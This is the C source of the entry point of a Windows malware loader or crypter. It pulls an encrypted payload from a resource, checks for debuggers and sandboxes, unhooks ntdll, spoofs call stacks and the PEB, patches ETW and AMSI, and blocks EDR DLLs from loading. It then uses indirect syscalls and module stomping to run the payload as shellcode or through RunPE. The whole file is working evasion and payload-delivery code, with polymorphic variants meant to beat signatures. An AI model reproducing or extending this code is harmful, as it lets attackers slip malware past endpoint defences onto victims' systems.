#include <Windows.h>
#include "Common.h"
#include "ApiHashing.h"
#include "Payload.h"
#include "Opsec.h"
#include "..\Engine\NtApi.h"
#include "..\Engine\RunPE.h"
#include "..\Engine\OpsecFlags.h"
#include "Syscalls.h"
#include "StackSpoof.h"
#include "ModuleStomping.h"
#include "Evasion.h"
#include "..\Engine\PayloadEnvelope.h"
#include "Unhooker.h"

#ifndef POLY_VARIANT
#define POLY_VARIANT 0
#endif

extern "C" {
    BOOL InitNtApi(void);
    void PolyIslands_Touch(void);
    extern volatile DWORD g_TlsDebugDetected;
}

typedef LPVOID   (WINAPI *pfnVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL     (WINAPI *pfnVirtualFree)(LPVOID, SIZE_T, DWORD);
typedef VOID     (WINAPI *pfnExitProcess)(UINT);
typedef VOID     (WINAPI *pfnExitThread_t)(DWORD);
typedef NTSTATUS (WINAPI *pfnNtProtect_t)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);

#define RESOLVE_API(TYPE, HMOD, HASH) ((TYPE)GetProcAddressH(HMOD, HASH))

typedef struct _LOADER_CTX {
    HMODULE         hKernel32;
    pfnExitProcess  pExitProcess;
    pfnVirtualAlloc pVirtualAlloc;
    pfnVirtualFree  pVirtualFree;

    PBYTE  pEncryptedPayload;
    DWORD  payloadSize;
    DWORD  mutatedStubSize;
    DWORD  origDecompSize;
    PAYLOAD_FOOTER footer;
    BYTE   dll_indices[3];
    DWORD  exportHash;
    DWORD  exportSeed;
    LPCSTR pExportArg;
    LPCSTR pSpoofExe;
    LPCSTR pSemaphoreName;
    DWORD  sleepFwdMs;
    DWORD  uptimeMin;
    DWORD  hammerMs;
    DWORD  opsecFlags;

    DWORD  dwProtectSsn;
    PVOID  pProtectTrampoline;
    BYTE*  pDecompressedPE;
    PVOID  pPayloadViewBase;
} LOADER_CTX;

static void Loader_Die(LOADER_CTX* ctx, UINT code) {
    if (ctx && ctx->pExitProcess) ctx->pExitProcess(LOADER_EXIT(code));
}

static BOOL Loader_InitApis(LOADER_CTX* ctx) {
    ApiHashing_InitHashes();

    ctx->hKernel32 = GetModuleHandleH(g_Hash_kernel32);
    if (!ctx->hKernel32) return FALSE;

#if POLY_VARIANT == 3
    ctx->pVirtualFree  = RESOLVE_API(pfnVirtualFree,  ctx->hKernel32, g_Hash_VirtualFree);
    ctx->pVirtualAlloc = RESOLVE_API(pfnVirtualAlloc, ctx->hKernel32, g_Hash_VirtualAlloc);
    ctx->pExitProcess  = RESOLVE_API(pfnExitProcess,  ctx->hKernel32, g_Hash_ExitProcess);
#else
    ctx->pExitProcess  = RESOLVE_API(pfnExitProcess,  ctx->hKernel32, g_Hash_ExitProcess);
    ctx->pVirtualAlloc = RESOLVE_API(pfnVirtualAlloc, ctx->hKernel32, g_Hash_VirtualAlloc);
    ctx->pVirtualFree  = RESOLVE_API(pfnVirtualFree,  ctx->hKernel32, g_Hash_VirtualFree);
#endif

    if (!ctx->pExitProcess || !ctx->pVirtualAlloc || !ctx->pVirtualFree) return FALSE;
    return TRUE;
}

static BOOL Loader_LoadPayload(LOADER_CTX* ctx, DWORD* pdwErr) {
    return GetPayloadFromResource(&ctx->pEncryptedPayload, &ctx->payloadSize,
                                  &ctx->mutatedStubSize, &ctx->origDecompSize,
                                  &ctx->footer, ctx->dll_indices, &ctx->exportHash,
                                  &ctx->pExportArg, &ctx->pSpoofExe, &ctx->pSemaphoreName,
                                  &ctx->sleepFwdMs, &ctx->uptimeMin, &ctx->hammerMs,
                                  &ctx->opsecFlags, pdwErr);
}

static void Loader_Evasion(LOADER_CTX* ctx) {
    Evasion_HammerDelay(ctx->hammerMs ? ctx->hammerMs : 3000, ctx->opsecFlags);
    if (Evasion_RunChecks(ctx->opsecFlags, ctx->pSemaphoreName, ctx->sleepFwdMs, ctx->uptimeMin))
        ctx->pExitProcess(0);
}

static DWORD Loader_InitSyscalls(LOADER_CTX* ctx) {
    (void)ctx;
    if (!Syscalls_Init()) return 29;
    if (!InitNtApi()) return 30;
    return 0;
}

static void Loader_Unhook(LOADER_CTX* ctx) {
    if (!(ctx->opsecFlags & OPSEC_FLAG_UNHOOK))
        return;
    if (ctx->opsecFlags & OPSEC_FLAG_UNHOOK_ALL)
        Unhook_RestoreAllDeep();
    else
        Unhook_RestoreAll();
}

static BOOL Loader_InitSpoof(LOADER_CTX* ctx) {
    if (ctx->opsecFlags & OPSEC_FLAG_NO_CALLSTACK) return TRUE;
    if (!StackSpoof_Init()) {
        Loader_Die(ctx, 40 + g_SpoofInitFailStep);
        return FALSE;
    }
    return TRUE;
}

static BOOL Loader_PatchEtw(LOADER_CTX* ctx) {
    if (ctx->opsecFlags & OPSEC_FLAG_NO_ETW) return TRUE;
    if (!Opsec_PatchEtw()) {
        Loader_Die(ctx, 60 + g_EtwFailStep);
        return FALSE;
    }
    return TRUE;
}

/* Soft-fail by design: a failed AMSI patch must not kill payload delivery.
 * Opsec_PatchAmsi no-ops when amsi.dll is not already mapped.
 *
 * Only fires when Builder marked the payload as AMSI-relevant (managed, or
 * --amsi forced it). Native payloads patch only when --amsi sets the flag;
 * otherwise the write into amsi.dll's .text would be a behavioural signature
 * that buys nothing when nothing is scanned. */
static void Loader_PatchAmsi(LOADER_CTX* ctx) {
    if (ctx->opsecFlags & OPSEC_FLAG_NO_AMSI) return;
    if (!(ctx->opsecFlags & PAYLOAD_FLAG_AMSI_PATCH)) return;
    Opsec_PatchAmsi();
}

/* ProcessSignaturePolicy / MicrosoftSignedOnly — "blockdlls" from cobalt-
 * strike parlance.  Blocks non-Microsoft-signed DLL loads process-wide:
 * EDR userland agents injected via LoadLibrary (in-process scanners,
 * hooking DLLs) are refused after this point.  Must run AFTER LoadPayload
 * (needs opsecFlags) and BEFORE anything that could load a 3rd-party DLL.
 * Soft-fail on old kernels (API exists since Win8).  DynamicCodePolicy is
 * deliberately NOT set — it would kill our own module-stomping writes. */
static void Loader_BlockDlls(LOADER_CTX* ctx) {
    if (ctx->opsecFlags & OPSEC_FLAG_NO_BLOCKDLLS) return;

    /* Resolve from kernelbase.dll, which holds the real export.  kernel32
     * also lists SetProcessMitigationPolicy, but only as an API-set forwarder
     * (api-ms-win-core-processthreads-l1-1-1); going straight to kernelbase
     * keeps this security-critical call independent of API-set resolution. */
    typedef BOOL (WINAPI *pfnSetProcMitPolicy_t)(DWORD, PVOID, SIZE_T);
    HMODULE hKernelBase = GetModuleHandleH(g_Hash_kernelbase);
    pfnSetProcMitPolicy_t pSetMit = (pfnSetProcMitPolicy_t)GetProcAddressH(
        hKernelBase, g_Hash_SetProcessMitigationPolicy);
    if (!pSetMit) return;

    /* PROCESS_MITIGATION_BINARY_SIGNATURE_POLICY is a DWORD of bit flags;
     * bit 0 = MicrosoftSignedOnly.  ProcessSignaturePolicy = 8. */
    DWORD policy = 1;
    pSetMit(8, &policy, sizeof(policy));
}

static BOOL Loader_DecryptAead(LOADER_CTX* ctx) {
    if (ctx->payloadSize < POLY_AEAD_TAG_LEN ||
        ctx->payloadSize - POLY_AEAD_TAG_LEN != ctx->footer.payload_plain_len) {
        return FALSE;
    }

    DWORD err = 0;
    if (!PayloadFormat_OpenPayload(&ctx->footer, ctx->pEncryptedPayload, &err)) {
        return FALSE;
    }

    ctx->exportSeed = *(DWORD*)ctx->footer.key;
    ctx->payloadSize = ctx->footer.payload_plain_len;

    custom_memset(ctx->footer.key, 0, sizeof(ctx->footer.key));
    return TRUE;
}

static void Loader_SpoofPeb(LOADER_CTX* ctx) {
    if (ctx->opsecFlags & OPSEC_FLAG_NO_PEB) return;

    static const BYTE kPrefixEnc[] = {
        0x25,0x5C,0x3A,0x31,0x0F,0x08,0x02,0x09,
        0x11,0x15,0x3A,0x35,0x1F,0x15,0x12,0x03,
        0x0B,0x55,0x54,0x3A
    };
    WCHAR spoofPathW[80];
    int   wpi = 0;
    for (int ii = 0; ii < 20; ii++) spoofPathW[wpi++] = (WCHAR)(kPrefixEnc[ii] ^ 0x66u);
    if (ctx->pSpoofExe) {
        const char* pNameA = ctx->pSpoofExe;
        while (*pNameA && wpi < 79) { spoofPathW[wpi++] = (WCHAR)(unsigned char)*pNameA++; }
    }
    spoofPathW[wpi] = L'\0';
    Opsec_SpoofPeb(spoofPathW);
}

/* POLY_VARIANT reorders independent OPSEC steps. MUST constraints preserved:
 *   Unhook/Spoof/ETW after InitNtApi; Spoof before spoofed Nt* preferred;
 *   AEAD payload before stomp; PEB after resource (always). */
static void Loader_OpsecPhase(LOADER_CTX* ctx) {
#if POLY_VARIANT == 1
    /* Spoof → Unhook → AEAD → PEB → ETW → AMSI */
    if (!Loader_InitSpoof(ctx)) return;
    Loader_Unhook(ctx);
    if (!Loader_DecryptAead(ctx)) { Loader_Die(ctx, 35); return; }
    Loader_SpoofPeb(ctx);
    if (!Loader_PatchEtw(ctx)) return;
    Loader_PatchAmsi(ctx);
#elif POLY_VARIANT == 2
    /* Unhook → Spoof → PEB → AEAD → ETW → AMSI */
    Loader_Unhook(ctx);
    if (!Loader_InitSpoof(ctx)) return;
    Loader_SpoofPeb(ctx);
    if (!Loader_DecryptAead(ctx)) { Loader_Die(ctx, 35); return; }
    if (!Loader_PatchEtw(ctx)) return;
    Loader_PatchAmsi(ctx);
#elif POLY_VARIANT == 3
    /* Spoof → Unhook → ETW → AMSI → AEAD → PEB
     * Unhook must precede ETW: it rewrites every differing ntdll .text page
     * from the clean KnownDlls copy, which would restore EtwEventWrite. */
    if (!Loader_InitSpoof(ctx)) return;
    Loader_Unhook(ctx);
    if (!Loader_PatchEtw(ctx)) return;
    Loader_PatchAmsi(ctx);
    if (!Loader_DecryptAead(ctx)) { Loader_Die(ctx, 35); return; }
    Loader_SpoofPeb(ctx);
#else
    /* V0 baseline: Unhook → Spoof → ETW → AMSI → AEAD → PEB */
    Loader_Unhook(ctx);
    if (!Loader_InitSpoof(ctx)) return;
    if (!Loader_PatchEtw(ctx)) return;
    Loader_PatchAmsi(ctx);
    if (!Loader_DecryptAead(ctx)) { Loader_Die(ctx, 35); return; }
    Loader_SpoofPeb(ctx);
#endif
}

static BOOL Loader_DecryptExec(LOADER_CTX* ctx) {
    PVOID  pOriginalDllBytes    = NULL;
    SIZE_T originalDllBytesSize = 0;
    PVOID  pOverloadViewBase    = NULL;

    PVOID execBuf;
    if (ctx->opsecFlags & OPSEC_FLAG_MODULE_OVERLOAD) {
        execBuf = ModuleOverload_Alloc(ctx->mutatedStubSize, ctx->dll_indices,
                                       &pOriginalDllBytes, &originalDllBytesSize,
                                       &pOverloadViewBase);
    } else {
        execBuf = ModuleStomp_Alloc(ctx->mutatedStubSize, ctx->dll_indices,
                                    &pOriginalDllBytes, &originalDllBytesSize);
    }

    if (!execBuf) {
        ctx->pVirtualFree(ctx->pEncryptedPayload, 0, MEM_RELEASE);
        Loader_Die(ctx, 33);
        return FALSE;
    }

    custom_memcpy(execBuf, ctx->pEncryptedPayload, ctx->mutatedStubSize);

    if (!Syscalls_GetParamsByHash(g_Hash_ZwProtectVirtualMemory,
                                  &ctx->dwProtectSsn, &ctx->pProtectTrampoline)) {
        custom_memset(execBuf, 0, ctx->mutatedStubSize);
        custom_memset(ctx->pEncryptedPayload, 0, ctx->payloadSize);
        ctx->pVirtualFree(ctx->pEncryptedPayload, 0, MEM_RELEASE);
        Loader_Die(ctx, 34);
        return FALSE;
    }

    SetSyscallParams(ctx->dwProtectSsn, ctx->pProtectTrampoline);
    pfnNtProtect_t pNtProtect = (pfnNtProtect_t)HellsHallSyscall;

    /* TRAP: execBuf points inside a .pdata function or the first executable
     * section fallback, so it is function-aligned but NOT page-aligned. NtProtectVirtualMemory rounds the
     * base address down to a page boundary and writes the rounded value back
     * through the pointer — passing &execBuf would silently retarget the
     * decryptor call below to the page base (garbage → crash).  Every protect
     * uses this throwaway copy; execBuf itself is only ever read. */
    PVOID  pPage        = execBuf;
    ULONG  dwOldProtect = 0;
    SIZE_T regionSize   = (SIZE_T)ctx->mutatedStubSize;

    SetSyscallParams(ctx->dwProtectSsn, ctx->pProtectTrampoline);
    NTSTATUS status = pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_EXECUTE_READ, &dwOldProtect);
    if (!NT_SUCCESS(status)) {
        custom_memset(execBuf, 0, ctx->mutatedStubSize);
        custom_memset(ctx->pEncryptedPayload, 0, ctx->payloadSize);
        ctx->pVirtualFree(ctx->pEncryptedPayload, 0, MEM_RELEASE);
        Loader_Die(ctx, 34);
        return FALSE;
    }

    PBYTE pCompressedPayload = ctx->pEncryptedPayload + ctx->mutatedStubSize;
    typedef void (*DecryptFn_t)(PBYTE pPayload);
    ((DecryptFn_t)execBuf)(pCompressedPayload);

    pPage      = execBuf;
    regionSize = (SIZE_T)ctx->mutatedStubSize;
    SetSyscallParams(ctx->dwProtectSsn, ctx->pProtectTrampoline);
    pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_READWRITE, &dwOldProtect);

    DWORD compressedSize = ctx->payloadSize - ctx->mutatedStubSize;
    ctx->pDecompressedPE = NULL;
    if (!DecompressPayload(pCompressedPayload, compressedSize,
                           &ctx->pDecompressedPE, ctx->origDecompSize)) {
        custom_memset(execBuf, 0, ctx->mutatedStubSize);
        custom_memset(ctx->pEncryptedPayload, 0, ctx->payloadSize);
        ctx->pVirtualFree(ctx->pEncryptedPayload, 0, MEM_RELEASE);
        Loader_Die(ctx, 34);
        return FALSE;
    }

    custom_memset(ctx->pEncryptedPayload, 0, ctx->payloadSize);
    ctx->pVirtualFree(ctx->pEncryptedPayload, 0, MEM_RELEASE);
    ctx->pEncryptedPayload = NULL;

    custom_memset(execBuf, 0, ctx->mutatedStubSize);

    /* Restore the stomped host when a backup exists, before the next loader
     * calls: the payload-host mapping below uses GetSystemDirectoryW/CreateFileW/Nt*
     * and must not run while a host function used by those calls is still zeroed
     * and non-exec. If the backup allocation failed, this block is skipped. */
    if (pOriginalDllBytes && originalDllBytesSize) {
        custom_memcpy(execBuf, pOriginalDllBytes, originalDllBytesSize);

        SIZE_T restoreSize  = originalDllBytesSize;
        PVOID  pRestoreBase = execBuf;      /* rounded down + written back by the kernel */
        SetSyscallParams(ctx->dwProtectSsn, ctx->pProtectTrampoline);
        pNtProtect((HANDLE)-1, &pRestoreBase, &restoreSize, PAGE_EXECUTE_READ, &dwOldProtect);

        SIZE_T freeSize = 0;
        pNtFreeVirtualMemory((HANDLE)-1, &pOriginalDllBytes, &freeSize, MEM_RELEASE);
    }

    /* Optional: back the payload with a host DLL image (MEM_IMAGE) instead of
     * RunPE's private mapping. Shellcode is unaffected. */
    if ((ctx->opsecFlags & OPSEC_FLAG_PAYLOAD_STOMP) &&
        !(ctx->opsecFlags & PAYLOAD_FLAG_IS_SHELLCODE) &&
        ctx->pDecompressedPE &&
        ctx->origDecompSize >= sizeof(IMAGE_DOS_HEADER) + sizeof(IMAGE_NT_HEADERS)) {
        PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)ctx->pDecompressedPE;
        if (pDos->e_magic == IMAGE_DOS_SIGNATURE && pDos->e_lfanew > 0 &&
            (DWORD)pDos->e_lfanew <= ctx->origDecompSize - sizeof(IMAGE_NT_HEADERS)) {
            PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(ctx->pDecompressedPE + pDos->e_lfanew);
            if (pNt->Signature == IMAGE_NT_SIGNATURE) {
                ctx->pPayloadViewBase = ModuleImage_Map(pNt->OptionalHeader.SizeOfImage,
                                                        ctx->dll_indices,
                                                        &ctx->pPayloadViewBase);
                if (!ctx->pPayloadViewBase)
                    g_OpsecDiag |= OPSEC_DIAG_PAYLOAD_STOMP_FALLBACK;
            }
        }
    }
    custom_memset(ctx->dll_indices, 0, sizeof(ctx->dll_indices));

    if (pOverloadViewBase)
        pNtUnmapViewOfSection((HANDLE)-1, pOverloadViewBase);

    return TRUE;
}

static void Loader_RunPayload(LOADER_CTX* ctx) {
    pfnNtProtect_t pNtProtect = (pfnNtProtect_t)HellsHallSyscall;
    ULONG dwOldProtect = 0;
    NTSTATUS status;

    if (ctx->opsecFlags & PAYLOAD_FLAG_IS_SHELLCODE) {
        SIZE_T scSize  = (SIZE_T)ctx->origDecompSize;
        PVOID  pScBase = ctx->pDecompressedPE;
        SetSyscallParams(ctx->dwProtectSsn, ctx->pProtectTrampoline);
        status = pNtProtect((HANDLE)-1, &pScBase, &scSize, PAGE_EXECUTE_READ, &dwOldProtect);
        if (!NT_SUCCESS(status)) {
            custom_memset(ctx->pDecompressedPE, 0, ctx->origDecompSize);
            ctx->pVirtualFree(ctx->pDecompressedPE, 0, MEM_RELEASE);
            Loader_Die(ctx, 36);
            return;
        }

        if (!(ctx->opsecFlags & OPSEC_FLAG_NO_CALLSTACK)) StackSpoof_Cleanup();

        void (*pShellcode)(void) = (void (*)(void))ctx->pDecompressedPE;
        pShellcode();

        /* RAW keep-alive: park loader thread only when Sleep resolves; otherwise
         * execution falls through to the wipe/free path below. */
        if (ctx->opsecFlags & OPSEC_FLAG_KEEP_ALIVE) {
            typedef VOID (WINAPI *pfnSleep_t)(DWORD);
            pfnSleep_t pSleep = (pfnSleep_t)GetProcAddressH(ctx->hKernel32, g_Hash_Sleep);
            if (pSleep) {
                for (;;) pSleep(0xFFFFFFFF);
            }
        }

        custom_memset(ctx->pDecompressedPE, 0, ctx->origDecompSize);
        ctx->pVirtualFree(ctx->pDecompressedPE, 0, MEM_RELEASE);
    } else {
        void (*pPreExec)(void) = (ctx->opsecFlags & OPSEC_FLAG_NO_CALLSTACK)
                                     ? NULL : StackSpoof_Cleanup;
        DWORD runPeRes = RunPE(ctx->pDecompressedPE, ctx->origDecompSize, ctx->exportHash,
                               ctx->exportSeed, ctx->pExportArg, pPreExec, ctx->opsecFlags,
                               ctx->pPayloadViewBase);

        custom_memset(ctx->pDecompressedPE, 0, ctx->origDecompSize);
        ctx->pVirtualFree(ctx->pDecompressedPE, 0, MEM_RELEASE);

        if (runPeRes != 0) {
            if (ctx->pPayloadViewBase)
                pNtUnmapViewOfSection((HANDLE)-1, ctx->pPayloadViewBase);
            Loader_Die(ctx, runPeRes);
            return;
        }
    }

    if (ctx->opsecFlags & OPSEC_FLAG_KEEP_ALIVE) {
        pfnExitThread_t pExitThread =
            (pfnExitThread_t)GetProcAddressH(ctx->hKernel32, g_Hash_ExitThread);
        if (pExitThread) pExitThread(0);
    }
    Loader_Die(ctx, 777);
}

extern "C" int EntryPoint() {
    LOADER_CTX ctx;
    custom_memset(&ctx, 0, sizeof(ctx));

    /* Keep mutation islands in the binary (no runtime effect). */
    PolyIslands_Touch();

    if (!Loader_InitApis(&ctx))
        return (int)LOADER_EXIT(ctx.pExitProcess ? 22 : 1);

    DWORD dwExtractionError = 0;
    if (!Loader_LoadPayload(&ctx, &dwExtractionError))
        Loader_Die(&ctx, dwExtractionError);

    /* The TLS callback runs before EntryPoint and can only record its verdict —
     * --disable tls is a metadata flag now, so the decision belongs here. */
    if (!(ctx.opsecFlags & OPSEC_FLAG_NO_TLS) && g_TlsDebugDetected)
        Loader_Die(&ctx, 45);

    Loader_BlockDlls(&ctx);

    Loader_Evasion(&ctx);

    {
        DWORD scErr = Loader_InitSyscalls(&ctx);
        if (scErr) Loader_Die(&ctx, scErr);
    }

    Loader_OpsecPhase(&ctx);

    /* --show-console: create the console BEFORE module stomping.  The stomped
     * DLLs pull in the legacy msvcrt.dll, whose _ioinit binds fd 0/1/2 in DllMain
     * — a console allocated later leaves them invalid for the payload's lifetime. */
    if (ctx.opsecFlags & OPSEC_FLAG_SHOW_CONSOLE)
        RunPE_SetupConsole(ctx.opsecFlags);

    if (!Loader_DecryptExec(&ctx))
        return (int)LOADER_EXIT(34);

    Loader_RunPayload(&ctx);
    return (int)LOADER_EXIT(777);
}
